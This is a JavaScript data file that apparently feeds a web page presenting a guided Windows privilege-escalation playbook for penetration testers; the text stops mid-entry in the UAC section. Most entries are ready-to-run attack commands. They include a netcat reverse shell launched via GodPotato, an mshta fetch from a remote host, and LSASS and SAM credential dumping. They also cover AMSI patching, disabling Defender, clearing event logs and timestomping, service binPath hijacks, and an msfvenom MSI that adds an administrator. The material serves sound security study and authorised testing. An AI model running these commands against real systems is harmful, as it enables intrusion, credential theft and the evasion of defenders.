/*
  WINDOWS PRIVILEGE ESCALATION MAP — data for windows-privesc-map.html

  Guided, operator-first playbook (same engine as the AD / Cloud maps). Breadth
  is deliberate: when you are out of ideas on a host, open "Out of ideas?" in the
  first stage and work the checklist — every item links to the stage that abuses
  it. Enumeration-focused; weaponisation detail lives in the linked theory/vuln
  pages. Rendered by assets/js/privmap-main.js (reads window.PRIVMAP_DATA).

  Schema per technique: { id, title, desc, cmds[], outcomes[], moveTo[],
  theory{label,url}, vuln{label,url}, cve{label,id,url}, branches[] }.
*/
window.PRIVMAP_DATA = {
  meta: {
    title: "Windows Privilege Escalation — Guided Playbook",
    version: "v2",
    note: "For authorised testing and study only. Start at the top, read your token, enumerate, then follow a finding to its stage. Stuck? Open 'Out of ideas?' and work the checklist."
  },
  palette: { slate: "#94a3b8", blue: "#3b9ee5", amber: "#f59e0b", violet: "#a78bfa", green: "#4ade80" },
  sections: [
    {
      id: "foothold", title: "Low-Privileged Shell", color: "#94a3b8", tag: "Start here",
      desc: "A shell as a standard user or service account. Orient and read your token first — most wins are a misconfiguration away, not a CVE.",
      techniques: [
        { id: "enum-token", title: "whoami /priv + /all — read your token first",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "Toolkit — Windows built-ins", url: "tool-detail.html?tool=windows-builtins" },
          desc: "The single highest-value check. An Enabled (or enable-able) dangerous privilege is usually a direct path to SYSTEM; your integrity level tells you whether UAC is in the way.",
          cmds: ["whoami /priv", "whoami /groups | findstr /i \"Label\"   # Medium = filtered token", "whoami /all"],
          outcomes: [{ label: "Enumeration done", color: "#94a3b8" }],
          moveTo: [
            { section: "token-privs", note: "a dangerous privilege is Enabled / enable-able" },
            { section: "domain-local", note: "domain-joined workstation (default LDAP config)" },
            { section: "uac", note: "you are a local admin stuck at Medium integrity" },
            { section: "evasion", note: "get quiet before you run tradecraft" }
          ] },
        { id: "enum-auto", title: "Automated enumeration (winPEAS / PrivescCheck / Seatbelt)",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          desc: "Run one automated pass to surface the whole misconfig surface quickly, then branch from what it flags. Prefer the quiet, targeted checks on a monitored host.",
          cmds: ["winPEAS.exe quiet cmd fast", ".\\PrivescCheck.ps1 -Extended", "Seatbelt.exe -group=all"],
          outcomes: [{ label: "Findings to triage", color: "#94a3b8" }],
          moveTo: [
            { section: "services", note: "weak service perms / unquoted paths / DLL hijack" },
            { section: "scheduled", note: "modifiable tasks or autoruns" },
            { section: "installer-apps", note: "AlwaysInstallElevated / writable PATH / app dirs" },
            { section: "stored-creds", note: "always hunt stored credentials" }
          ] },
        { id: "enum-lotl", title: "Living off the land (native, no uploads)",
          theory: { label: "BloodHound & AD Enumeration", url: "theory/2026-10-09-bloodhound-ad-enumeration.html" },
          vuln: { label: "Toolkit — Windows built-ins", url: "tool-detail.html?tool=windows-builtins" },
          desc: "No internet / EDR watching / can't stage tooling? Enumerate with signed built-ins only (net/net1, dsquery LDAP filters, wmic, PowerShell, sc, schtasks).",
          cmds: ["systeminfo & hostname & whoami /all", "sc query state= all | findstr SERVICE_NAME", "schtasks /query /fo LIST /v | findstr /i \"TaskName Run As User\""],
          outcomes: [{ label: "Enumeration done", color: "#94a3b8" }],
          moveTo: [{ section: "stored-creds", note: "sweep for stored secrets" }] },
        { id: "stuck", title: "\u27f3 Out of ideas? run the full checklist",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          desc: "When nothing obvious lands, systematically re-walk every escalation surface. Each branch below names the check and the stage that abuses it — tick through them in order.",
          cmds: ["winPEAS.exe quiet cmd fast        # re-run broad, then verify each hit by hand"],
          branches: [
            { label: "1. Token privileges", note: "whoami /priv — SeImpersonate/SeAssignPrimaryToken, SeBackup/SeRestore, SeDebug, SeManageVolume, SeTakeOwnership, SeLoadDriver.", cmds: ["whoami /priv"], outcomes: [{ label: "Dangerous privileges", color: "#3b9ee5" }] },
            { label: "2. Services", note: "writable service binary/dir, weak service DACL (reconfig binPath), unquoted path with a space, service DLL from a writable dir, writable service registry key.", cmds: ["accesschk.exe -uwcqv \"Everyone\" * /accepteula", "wmic service get name,pathname,startname | findstr /i /v \"C:\\Windows\""], outcomes: [{ label: "Service misconfig", color: "#3b9ee5" }] },
            { label: "3. Scheduled tasks & autoruns", note: "a SYSTEM task running a writable script/binary; writable Run key or Startup item.", cmds: ["schtasks /query /fo LIST /v | findstr /i \"TaskName Run As User\""], outcomes: [{ label: "Scheduled / autorun", color: "#f59e0b" }] },
            { label: "4. Installer & app policy", note: "AlwaysInstallElevated (both keys = 1), a writable %PATH% entry before a privileged binary, a writable installed-app directory.", cmds: ["reg query HKLM\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated", "reg query HKCU\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated"], outcomes: [{ label: "Installer / app", color: "#f59e0b" }] },
            { label: "5. Stored credentials", note: "unattend.xml, GPP cpassword, Winlogon autologon, cmdkey / Credential Manager, DPAPI, PowerShell history, config files, saved Wi-Fi.", cmds: ["cmdkey /list", "findstr /spin \"password\" C:\\*.xml C:\\*.ini C:\\*.config 2>nul"], outcomes: [{ label: "Credentials", color: "#a78bfa" }] },
            { label: "6. UAC (if local admin at Medium)", note: "auto-elevating binaries / registry hijacks / GUI (msconfig, MMC, azman) reach High with no prompt.", cmds: ["whoami /groups | findstr /i \"Label\""], outcomes: [{ label: "UAC bypass", color: "#3b9ee5" }] },
            { label: "7. Kernel / CVE", note: "match the build + missing hotfixes to a known local-SYSTEM exploit (and look for a loadable vulnerable driver / BYOVD).", cmds: ["systeminfo", "wmic qfe get HotFixID,InstalledOn"], outcomes: [{ label: "Kernel / CVE", color: "#3b9ee5" }] },
            { label: "8. Domain-joined workstation", note: "a plain domain user can reach SYSTEM via Kerberos relay-to-self (KrbRelayUp) while LDAP signing is unenforced — no local admin needed.", cmds: ["systeminfo | findstr /i Domain"], outcomes: [{ label: "Kerberos relay", color: "#3b9ee5" }] }
          ],
          moveTo: [
            { section: "token-privs", note: "finding 1" },
            { section: "domain-local", note: "finding 8 — domain-joined" },
            { section: "services", note: "finding 2" },
            { section: "scheduled", note: "finding 3" },
            { section: "installer-apps", note: "finding 4" },
            { section: "stored-creds", note: "finding 5" },
            { section: "uac", note: "finding 6" },
            { section: "gui-interactive", note: "interactive/RDP/kiosk session" },
            { section: "kernel", note: "finding 7" },
            { section: "evasion", note: "stay quiet while you work the list" }
          ] }
      ]
    },
    {
      id: "evasion", title: "Evasion & OPSEC", color: "#a78bfa", tag: "stay quiet",
      desc: "Blend in while you enumerate and escalate — noise, not capability, is what gets a foothold burned. Match the technique to how you are operating: a remote shell (cmd/PowerShell), an interactive GUI/RDP session, or tools driven from Kali over a pivot.",
      techniques: [
        { id: "ev-remoteshell", title: "Remote shell — beat AMSI & script-block logging",
          theory: { label: "AMSI Bypass (modern)", url: "theory/2026-10-08-amsi-bypass-modern.html" },
          vuln: { label: "Windows Telemetry & PowerShell Logging", url: "theory/2026-09-23-windows-telemetry-logging.html" },
          desc: "On a cmd/PowerShell beacon the loud tells are AMSI (scans every script/assembly) and Script Block (4104) / Module (4103) logging. Neutralise them in-process before running tradecraft, and keep execution in memory rather than dropping files.",
          cmds: [
            "# patch AMSI in-process (AmsiScanBuffer / amsiInitFailed) before loading tooling",
            "powershell -ep bypass -enc <base64>     # avoid plaintext scripts on the command line",
            "powershell -version 2                   # no 4104 logging on v2 (the downgrade itself logs event 400)",
            "# prefer reflective / execute-assembly loads over writing a .exe to disk"
          ],
          outcomes: [{ label: "Tooling runs unflagged", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "now enumerate quietly" }] },
        { id: "ev-applocker", title: "Run blocked code (AppLocker / WDAC)",
          theory: { label: "AppLocker / WDAC Bypass", url: "theory/2026-10-08-applocker-bypass.html" },
          desc: "If a script or binary is blocked, execute through a trusted LOLBin or from a default-writable, allow-listed path instead of fighting the policy.",
          cmds: [
            "installutil.exe /logfile= /LogToConsole=false /U C:\\runme.exe",
            "mshta.exe http://<ip>/x.hta   ;   msbuild.exe payload.xml",
            "# or stage in an allow-listed writable dir: C:\\Windows\\Tasks , C:\\Windows\\Temp"
          ],
          outcomes: [{ label: "Blocked code runs", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "continue — execution restored" }] },
        { id: "ev-defender", title: "Blind Defender / EDR",
          theory: { label: "Windows Defense Evasion", url: "theory/2026-09-23-defense-evasion.html" },
          vuln: { label: "In-Memory Tradecraft", url: "theory/2026-09-23-in-memory-tradecraft.html" },
          desc: "Check what is watching, then reduce it. Exclusions / RTP-off need admin and are loud; in-memory execution and clean (obfuscated) binaries avoid the AV entirely; BYOVD kills EDR callbacks from the kernel.",
          cmds: [
            "Get-MpComputerStatus ; Get-MpPreference | ft Exclusion*",
            "Add-MpPreference -ExclusionPath C:\\temp          # admin: stage from an excluded path",
            "Set-MpPreference -DisableRealtimeMonitoring $true # admin, loud — prefer not to",
            "# in-memory execute-assembly / reflective load instead of touching disk"
          ],
          outcomes: [{ label: "AV/EDR reduced", color: "#a78bfa" }],
          moveTo: [{ section: "kernel", note: "BYOVD to disable EDR from the kernel" }, { section: "foothold", note: "continue under cover" }] },
        { id: "ev-gui", title: "GUI / RDP session hygiene",
          theory: { label: "Windows Telemetry & PowerShell Logging", url: "theory/2026-09-23-windows-telemetry-logging.html" },
          desc: "An interactive RDP/console session sidesteps much command-line telemetry, but leaves a Type-10 logon and GUI actions still hit the event log. Don't lock out the real user, don't trip a prompt, and clear the session artifacts you create.",
          cmds: [
            "query user                        # don't act on a box someone is actively using",
            "# don't save creds in mstsc; clear Run/typed-path MRU and the RDP bitmap cache after",
            "# operate during the user's normal hours so a Type-10 logon blends in"
          ],
          outcomes: [{ label: "Interactive, low-signal", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "enumerate from the GUI" }] },
        { id: "ev-kali", title: "From Kali — blend over the pivot",
          theory: { label: "Windows Defense Evasion", url: "theory/2026-09-23-defense-evasion.html" },
          vuln: { label: "Toolkit — Windows built-ins", url: "tool-detail.html?tool=windows-builtins" },
          desc: "Driving impacket / nxc from Kali, the traffic should look internal. Pivot through a foothold (SOCKS) so it egresses from a real host, authenticate with Kerberos so it reads as normal, pace scans, and never drop a signatured binary unmodified.",
          cmds: [
            "proxychains -q nxc smb 10.0.0.0/24 -u user -H <hash>   # egresses from the foothold, not Kali",
            "export KRB5CCNAME=t.ccache ; <impacket> -k -no-pass    # Kerberos blends with normal auth",
            "# obfuscate / pack signatured tools; prefer LOTL built-ins for enumeration"
          ],
          outcomes: [{ label: "Traffic looks internal", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "run the op through the pivot" }] },
        { id: "ev-logs", title: "Timestomp & log cleanup (last resort)",
          theory: { label: "Windows Telemetry & PowerShell Logging", url: "theory/2026-09-23-windows-telemetry-logging.html" },
          desc: "Clearing logs is itself a high-fidelity alert (event 1102 / 104). Prefer never generating the event; if you must, be surgical and expect it to be noticed — and log the change for clean-up.",
          cmds: [
            "wevtutil cl Security      # clears the Security log AND logs event 1102 — very loud",
            "# timestomp a dropped file to blend with its folder:",
            "(Get-Item x.exe).LastWriteTime = (Get-Item C:\\Windows\\System32\\cmd.exe).LastWriteTime"
          ],
          outcomes: [{ label: "Traces reduced", color: "#a78bfa" }],
          moveTo: [{ section: "system", note: "finish the objective" }] }
      ]
    },
    {
      id: "token-privs", title: "Dangerous Token Privileges", color: "#3b9ee5", tag: "whoami /priv",
      desc: "Service accounts (IIS, MSSQL, scheduled jobs) frequently hold a privilege that is a direct route to SYSTEM. A privilege shown Disabled still counts — the tool that uses it enables it.",
      techniques: [
        { id: "impersonate", title: "SeImpersonate / SeAssignPrimaryToken (Potato)",
          theory: { label: "Windows Token Abuse & Potato Attacks", url: "theory/2026-10-09-windows-token-potato.html" },
          vuln: { label: "Token Impersonation", url: "vuln-detail.html?vuln=token-impersonation" },
          desc: "Coerce a SYSTEM service to authenticate to a local listener you control, capture its token, and impersonate it. Which 'Potato' works depends on the Windows build and what is running — pick from the branches.",
          cmds: ["whoami /priv | findstr /i \"Impersonate AssignPrimaryToken\""],
          branches: [
            { label: "GodPotato / SigmaPotato — the current default", note: "Broad coverage Server 2012–2022 and Win8–11 via a DCOM/RPC coercion; needs only SeImpersonate. SigmaPotato is a .NET-reflection fork that runs in memory.", cmds: ["GodPotato.exe -cmd \"cmd /c whoami\"", "GodPotato.exe -cmd \"nc.exe <ip> <port> -e cmd.exe\""], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "PrintSpoofer — when the Print Spooler is up", note: "Abuses the spooler's named pipe. The go-to on Win10 / Server 2016–2019 where Spooler runs.", cmds: ["PrintSpoofer.exe -i -c cmd.exe"], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "RoguePotato — Spooler off, DCOM reachable", note: "Redirects the OXID resolver through an attacker relay (needs outbound/redirect of 135). Works on Win10 1809+ / Server 2019.", cmds: ["RoguePotato.exe -r <attacker-ip> -e \"cmd.exe\" -l 9999"], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "EfsPotato / SweetPotato — EFSRPC coercion", note: "Uses the MS-EFSR pipe; SweetPotato bundles several coercion methods (EfsRpc, PrintSpoofer, DCOM).", cmds: ["SweetPotato.exe -e EfsRpc -p cmd.exe -a \"/c whoami\"", "SharpEfsPotato.exe -p C:\\Windows\\System32\\cmd.exe -a \"/c whoami\""], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "JuicyPotatoNG / JuicyPotato (legacy)", note: "JuicyPotatoNG targets Win10/11 and Server 2019/2022; the original JuicyPotato only works pre-Server 2019 / pre-Win10 1809 where the DCOM CLSID trick is unpatched.", cmds: ["JuicyPotatoNG.exe -t * -p C:\\Windows\\System32\\cmd.exe -a \"/c whoami\""], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] }
          ],
          moveTo: [{ section: "system", note: "a Potato hands you SYSTEM" }] },
        { id: "backup", title: "SeBackup / SeRestore",
          theory: { label: "Windows Credential Storage", url: "theory/2026-08-18-windows-credential-storage.html" },
          vuln: { label: "SeBackup / SeRestore Abuse", url: "vuln-detail.html?vuln=sebackup-serestore" },
          desc: "SeBackup reads any file ignoring the DACL — copy the SAM + SYSTEM hives (or NTDS.dit on a DC) and extract hashes offline. SeRestore writes any file — overwrite a service binary, a SYSTEM-loaded DLL, or utilman.exe.",
          cmds: ["whoami /priv | findstr /i \"Backup Restore\"", "reg save hklm\\sam C:\\Users\\Public\\sam.hive /y & reg save hklm\\system C:\\Users\\Public\\system.hive /y", "robocopy /b C:\\Windows\\System32\\config C:\\Users\\Public SAM SYSTEM"],
          outcomes: [{ label: "SYSTEM creds", color: "#f59e0b" }],
          moveTo: [{ section: "stored-creds", note: "secretsdump the hives -> Administrator hash" }, { section: "system", note: "pass/crack the admin hash" }] },
        { id: "debug", title: "SeDebug",
          theory: { label: "LSASS Dumping & Credential Extraction", url: "theory/2026-10-09-lsass-credential-extraction.html" },
          vuln: { label: "LSASS Dumping", url: "vuln-detail.html?vuln=lsass-dumping" },
          desc: "Open any process. Read or inject into a SYSTEM process, or dump LSASS for everyone's credentials.",
          cmds: ["whoami /priv | findstr /i debug", "# dump LSASS (then parse offline):", "rundll32 C:\\Windows\\System32\\comsvcs.dll, MiniDump <lsass_pid> C:\\temp\\lsass.dmp full"],
          outcomes: [{ label: "SYSTEM creds", color: "#f59e0b" }],
          moveTo: [{ section: "stored-creds", note: "parse the dump for hashes/tickets" }, { section: "system", note: "inject into a SYSTEM process" }] },
        { id: "managevolume", title: "SeManageVolume",
          theory: { label: "Windows Token Abuse & Potato Attacks", url: "theory/2026-10-09-windows-token-potato.html" },
          desc: "'Perform volume maintenance tasks' — the public SeManageVolumeExploit sets the DACL on C:\\Windows to grant Users full control; from there drop a DLL a SYSTEM service loads (e.g. the missing WptsExtensions.dll loaded by Task Scheduler).",
          cmds: ["whoami /priv | findstr /i ManageVolume", "SeManageVolumeExploit.exe   # grants write over C:\\Windows", "# then plant a hijackable DLL a SYSTEM process loads"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "services", note: "DLL-hijack a SYSTEM service" }, { section: "system", note: "SYSTEM on next load/reboot" }] },
        { id: "takeownership", title: "SeTakeOwnership",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          desc: "Take ownership of any securable object, then rewrite its DACL to grant yourself write — e.g. a SYSTEM service binary or utilman.exe — and trigger it.",
          cmds: ["whoami /priv | findstr /i Ownership", "takeown /f C:\\Windows\\System32\\Utilman.exe", "icacls C:\\Windows\\System32\\Utilman.exe /grant <user>:F"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "gui-interactive", note: "swap utilman.exe -> logon-screen SYSTEM shell" }, { section: "system", note: "overwrite a SYSTEM binary" }] },
        { id: "loaddriver", title: "SeLoadDriver (BYOVD)",
          theory: { label: "Process Injection — Concepts & Detection", url: "theory/2026-10-15-process-injection-and-loaders.html" },
          desc: "Load a driver. Register and load a known-vulnerable signed driver, then exploit it for kernel code execution — also the usual way to blind EDR.",
          cmds: ["whoami /priv | findstr /i LoadDriver", "# register a service key pointing at the vulnerable .sys, then NtLoadDriver"],
          outcomes: [{ label: "Kernel / SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "kernel", note: "exploit the loaded driver" }, { section: "system", note: "kernel code exec" }] }
      ]
    },
    {
      id: "domain-local", title: "Domain-Joined → SYSTEM (Kerberos relay)", color: "#3b9ee5", tag: "domain-joined",
      desc: "On a domain-joined workstation a plain domain user — no local admin, no special privilege — can often reach SYSTEM by abusing Kerberos relay against the machine's own account. These are default-configuration attacks, not CVEs: they keep working until the domain enforces LDAP signing / channel binding.",
      techniques: [
        { id: "krbrelayup", title: "KrbRelayUp — no-fix local SYSTEM",
          theory: { label: "Resource-Based Constrained Delegation", url: "theory/2026-08-18-delegation.html" },
          vuln: { label: "AD Attack Map", url: "ad-map.html" },
          desc: "Trigger local Kerberos auth, relay it to LDAP on a DC, and give yourself control of the computer object, then S4U to mint a SYSTEM service ticket for the local host. Works in default AD where LDAP signing is not enforced and MachineAccountQuota > 0.",
          cmds: ["systeminfo | findstr /i \"Domain\"   # domain-joined, and not a DC?", "KrbRelayUp.exe full -m rbcd -d <domain> -cn <host>          # -> SYSTEM shell", "KrbRelayUp.exe full -m shadowcred -d <domain> -cn <host>    # if MachineAccountQuota = 0"],
          branches: [
            { label: "RBCD method (MachineAccountQuota > 0)", note: "Add an attacker-controlled computer account and set resource-based constrained delegation on the victim's machine object, then S4U2self/S4U2proxy to impersonate a local admin to the host.", cmds: ["KrbRelayUp.exe full -m rbcd -cn <host>"], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] },
            { label: "Shadow-Credentials method (MAQ = 0)", note: "When you cannot add a computer account, write msDS-KeyCredentialLink on the victim object (Shadow Credentials / Whisker) and PKINIT for its TGT instead — same S4U finish.", cmds: ["KrbRelayUp.exe full -m shadowcred -cn <host>"], outcomes: [{ label: "SYSTEM", color: "#4ade80" }] }
          ],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }, { label: "blocked: LDAP signing on", color: "#64748b" }],
          moveTo: [{ section: "system", note: "KrbRelayUp returns a SYSTEM shell" }] },
        { id: "coerce-relay", title: "Coerce & relay (the broader class)",
          theory: { label: "Coercion & NTLM Relay", url: "theory/2026-08-18-coercion-ntlm-relay.html" },
          vuln: { label: "AD Attack Map", url: "ad-map.html" },
          desc: "KrbRelayUp is one instance of coerce-and-relay. The same primitive — coerce a machine to authenticate, relay it to LDAP / ADCS / SMB — underpins ADCS ESC8, RBCD takeovers and relay-to-DC. The AD map owns the full tradecraft; on a single host, relay-to-self is the local-SYSTEM angle.",
          cmds: ["# coerce (PetitPotam / PrinterBug / DFSCoerce) -> relay (ntlmrelayx / KrbRelay)", "# see the AD map's relay stage for target selection"],
          outcomes: [{ label: "SYSTEM / domain", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "local SYSTEM via relay-to-self" }] }
      ]
    },
    {
      id: "services", title: "Service Misconfigurations", color: "#3b9ee5", tag: "services",
      desc: "Services usually run as SYSTEM, so any input a low-priv user controls — the binary, its folder, the config, the registry key, a DLL it loads — is a path to SYSTEM.",
      techniques: [
        { id: "weak-perms", title: "Writable service binary or directory",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "Service & Registry Misconfigurations", url: "vuln-detail.html?vuln=windows-service-privesc" },
          desc: "If you can overwrite a SYSTEM service's executable (or drop a DLL/exe into its folder), it runs your code on the next start.",
          cmds: ["accesschk.exe -quvw \"Everyone\" \"C:\\Path\\service.exe\" /accepteula", "copy /y payload.exe \"C:\\Path\\service.exe\"", "sc stop <svc> & sc start <svc>"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "SYSTEM on restart" }] },
        { id: "weak-dacl", title: "Weak service DACL (reconfigure binPath)",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "Service & Registry Misconfigurations", url: "vuln-detail.html?vuln=windows-service-privesc" },
          desc: "SERVICE_CHANGE_CONFIG on a SYSTEM service lets you repoint its binary (note the space after binPath=).",
          cmds: ["accesschk.exe -uwcqv \"Everyone\" * /accepteula   # services you can reconfigure", "sc config <svc> binPath= \"C:\\temp\\rev.exe\" obj= LocalSystem", "sc stop <svc> & sc start <svc>"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "service runs your binary as SYSTEM" }] },
        { id: "unquoted", title: "Unquoted service path",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "Service & Registry Misconfigurations", url: "vuln-detail.html?vuln=windows-service-privesc" },
          desc: "A space in an unquoted path makes Windows try each earlier token first — plant C:\\Program.exe for 'C:\\Program Files\\...'. You need write to that earlier directory.",
          cmds: ["wmic service get name,pathname,startname | findstr /i /v \"\\\"\" | findstr /i /v \"C:\\Windows\"", "# drop the earlier-path binary, then restart the service"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "earlier-path binary runs as SYSTEM" }] },
        { id: "dll-hijack", title: "DLL hijack / phantom DLL",
          theory: { label: "Process Injection — Concepts & Detection", url: "theory/2026-10-15-process-injection-and-loaders.html" },
          desc: "A privileged service that loads a DLL from a writable directory (or looks for one that does not exist) runs your DLL in its context.",
          cmds: ["# ProcMon: filter Result = NAME NOT FOUND, Path ends with .dll, in a writable dir", "# drop a matching DLL (DllMain -> your payload) and restart the service"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "DLL loads into the privileged process" }] },
        { id: "reg-imagepath", title: "Writable service registry key",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "Service & Registry Misconfigurations", url: "vuln-detail.html?vuln=windows-service-privesc" },
          desc: "Write access to HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc> lets you change ImagePath even when sc denies you — same effect as a weak DACL.",
          cmds: ["accesschk.exe -kwuqsv \"Everyone\" hklm\\System\\CurrentControlSet\\Services /accepteula", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc> /v ImagePath /t REG_EXPAND_SZ /d \"C:\\temp\\rev.exe\" /f"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "service starts your binary" }] }
      ]
    },
    {
      id: "scheduled", title: "Scheduled Tasks & Autoruns", color: "#f59e0b", tag: "scheduled",
      desc: "A privileged task or autorun that executes something you can write, on a trigger you can reach.",
      techniques: [
        { id: "tasks", title: "Modifiable scheduled task",
          theory: { label: "Windows Persistence", url: "theory/2026-10-09-windows-persistence.html" },
          desc: "A task running as SYSTEM/admin whose script, binary, or containing folder is writable. Overwrite the target and wait for (or force) the trigger.",
          cmds: ["schtasks /query /fo LIST /v | findstr /i \"TaskName Run As User Task To Run\"", "# check the ACL on the Task To Run target; overwrite it if writable"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }, { label: "admin at logon", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "task runs your code" }] },
        { id: "autoruns", title: "Writable autorun (Run keys / Winlogon)",
          theory: { label: "Windows Persistence", url: "theory/2026-10-09-windows-persistence.html" },
          desc: "A writable Run/RunOnce value, Winlogon Userinit/Shell, or a referenced binary used by a higher-priv logon runs your code when that user logs in.",
          cmds: ["# enumerate autoruns (winPEAS 'Autoruns' / Sysinternals autorunsc)", "autorunsc.exe -a * -ct /accepteula"],
          outcomes: [{ label: "admin at logon", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "code runs in the higher-priv logon" }] },
        { id: "startup-folder", title: "Writable Startup folder",
          theory: { label: "Windows Persistence", url: "theory/2026-10-09-windows-persistence.html" },
          desc: "If the all-users Startup folder is writable, a shortcut/binary there runs in the context of the next user (often an admin) to log on.",
          cmds: ["icacls \"C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\"", "# drop a payload/.lnk; fires at the next interactive logon"],
          outcomes: [{ label: "admin at logon", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "runs when an admin logs on" }] }
      ]
    },
    {
      id: "installer-apps", title: "Installer & App Misconfig", color: "#f59e0b", tag: "policy / apps",
      desc: "Policy and third-party-app weaknesses that hand a normal user SYSTEM or admin code execution.",
      techniques: [
        { id: "awe", title: "AlwaysInstallElevated",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "Service & Registry Misconfigurations", url: "vuln-detail.html?vuln=windows-service-privesc" },
          desc: "If both policy keys are 1, any user can install an MSI that runs as SYSTEM.",
          cmds: ["reg query HKCU\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated", "reg query HKLM\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated", "msfvenom -p windows/x64/exec CMD='net localgroup administrators <user> /add' -f msi -o e.msi", "msiexec /quiet /qn /i e.msi"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "the MSI runs as SYSTEM" }] },
        { id: "path-hijack", title: "Writable %PATH% entry (search-order hijack)",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          desc: "A world-writable directory that appears early in the system %PATH% lets you plant a binary/DLL that a privileged service or task resolves before the real one.",
          cmds: ["# system PATH:", "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment\" /v Path", "icacls C:\\that\\path\\dir   # writable by you + used by a privileged process?"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }],
          moveTo: [{ section: "system", note: "privileged process resolves your binary" }] },
        { id: "app-dll", title: "Writable installed-app directory",
          theory: { label: "Process Injection — Concepts & Detection", url: "theory/2026-10-15-process-injection-and-loaders.html" },
          desc: "Third-party apps often install to a writable folder yet run an updater/helper as SYSTEM or at another user's logon. Drop a sideloadable DLL or replace the helper exe.",
          cmds: ["icacls \"C:\\Program Files\\<vendor>\" /t 2>nul | findstr /i \"Everyone Users (M) (W) (F)\"", "# plant a DLL the app loads, or replace a helper the SYSTEM updater runs"],
          outcomes: [{ label: "SYSTEM", color: "#4ade80" }, { label: "admin at logon", color: "#f59e0b" }],
          moveTo: [{ section: "system", note: "the privileged helper loads your code" }] }
      ]
    },
    {
      id: "uac", title: "UAC Bypass (medium \u2192 high)", color: "#3b9ee5", tag: "integrity",
      desc: "You are in the local Administrators group but running at Medium integrity (a filtered token). A UAC bypass gets you a High-integrity context without a prompt — not a cross-account jump, but it unlocks the SYSTEM routes.",
      techniques: [
        { id: "uac-registry", title: "Auto-elevate + registry/COM hijack",
          theory: { label: "Windows Access Tokens & UAC", url: "theory/2026-08-18-windows-tokens-uac.html" },
          vuln: { label: "UAC Bypass", url: "vuln-detail.html?vuln=uac-bypass" },
          desc: "Signed auto-elevating binaries read an attacker-writable HKCU handler, or an elevated COM object is created fileless. fodhelper / computerdefaults / sdclt and the CMSTPLUA COM moniker are the current staples (the classic eventvwr hijack is long patched) — UACME automates 70+.",
          cmds: ["whoami /groups | findstr /i \"Label\"   # confirm Medium", "reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /ve /d \"cmd.exe /c start cmd.exe\" /f", "reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /v DelegateExecute /t REG_SZ /d \"\" /f", "fodhelper.exe"],
          outcomes: [{ label: "high integrity", color: "#4ade80" }],
          moveTo: [{ section: "token-privs", note: "High integrity -> your token's privileges unlock" }, { section: "system", note: "elevated routes open up" }] },
        { id: "uac-gui", title: "GUI / interactive UAC bypass",
          theory: { label: "Windows Local Privilege Escalation", url: "theory/2026-10-15-windows-local-privilege-escalation.html" },
          vuln: { label: "UAC Bypass (GUI methods)", url: "vuln-detail.html?vuln=uac-bypass" },
          desc: "On an interactive/RDP session, spawn a shell from an auto-elevating GUI with no registry write: msconfig Tools->Launch, an MMC snap-in's Help Topics / Export-List / file dialog (azman.msc, UACME #55), or a 'highest privileges' scheduled task.",
